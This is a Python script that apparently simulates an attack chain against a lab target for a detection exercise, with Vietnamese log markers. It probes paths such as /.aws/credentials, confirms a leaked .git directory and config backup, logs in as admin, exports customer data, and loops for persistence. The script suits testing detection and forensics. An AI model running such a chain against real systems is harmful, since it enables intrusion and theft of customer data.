#!/usr/bin/env python3
import urllib.request, urllib.parse, http.cookiejar, random, time, sys

B = "http://target"

UAS = [
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
    "curl/8.5.0",
    "python-requests/2.31.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Gecko/20100101 Firefox/128.0",
]

def log(msg):
    print(time.strftime("%Y-%m-%d %H:%M:%S"), msg)
    sys.stdout.flush()

def session():
    cj = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def get(op, path):
    req = urllib.request.Request(B + path, headers={"User-Agent": random.choice(UAS)})
    try:
        with op.open(req, timeout=5) as r:
            return r.getcode(), r.read().decode(errors="ignore")
    except urllib.error.HTTPError as e:
        return e.code, ""
    except Exception as e:
        return None, str(e)

def post(op, path, data):
    d = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(B + path, d, headers={"User-Agent": random.choice(UAS)})
    try:
        with op.open(req, timeout=5) as r:
            return r.getcode(), r.read().decode(errors="ignore")
    except urllib.error.HTTPError as e:
        return e.code, ""
    except Exception as e:
        return None, str(e)

op = session()
for _ in range(120):
    c, _b = get(op, "/")
    if c:
        break
    time.sleep(2)
log("MARKER attacker: app da san sang, bat dau chuoi tan cong")

NOISE_PATHS = [
    "/admin-old", "/backup", "/uploads/shell.php", "/wp-login.php", "/phpmyadmin",
    "/.aws/credentials", "/server-status", "/.htaccess", "/vendor/", "/composer.json",
    "/console", "/debug", "/test.php", "/old/index.php", "/db.sql",
]

def noise_burst(n):
    for _ in range(n):
        p = random.choice(NOISE_PATHS) + str(random.randint(1, 999))
        get(op, p)
        time.sleep(random.uniform(0.3, 1.2))

log("MARKER attacker: bat dau quet nhieu (noise)")
noise_burst(65)

for _ in range(3):
    get(op, "/.git/HEAD")
    time.sleep(random.uniform(1, 3))

LEAK_PATHS = ["/.git/HEAD", "/.git/config", "/.git/logs/HEAD", "/config.php.bak-BAKNUM"]

def confirm_leak():
    ok = True
    for p in LEAK_PATHS:
        c, _b = get(op, p)
        if c != 200:
            ok = False
        time.sleep(random.uniform(0.5, 1.5))
    return ok

for attempt in range(30):
    if confirm_leak():
        log("MARKER attacker: TIME_LEAK - da tai duoc artifact bi lo")
        break
    time.sleep(5)
else:
    log("MARKER attacker: CANH BAO khong tai duoc artifact lo sau nhieu lan thu")


time.sleep(120)

def try_login():
    c, _b = post(op, "/login.php", {"username": "admin", "password": "Adm-ADMNUM"})
    return c == 200

for attempt in range(30):
    if try_login():
        log("MARKER attacker: TIME_LOGIN - dang nhap admin thanh cong")
        break
    time.sleep(5)
else:
    log("MARKER attacker: CANH BAO dang nhap that bai sau nhieu lan thu")

time.sleep(120)

def try_export():
    c, _b = get(op, "/export.php")
    return c == 200

for attempt in range(30):
    if try_export():
        log("MARKER attacker: TIME_EXPORT - da xuat du lieu khach hang")
        break
    time.sleep(5)
else:
    log("MARKER attacker: CANH BAO xuat du lieu that bai sau nhieu lan thu")

log("MARKER attacker: chuyen sang vong lap dinh ky (kiem tra ton tai)")
while True:
    try_login()
    get(op, "/config.php.bak-BAKNUM")
    get(op, "/favicon.ico")
    noise_burst(5)
    time.sleep(random.uniform(60, 90))
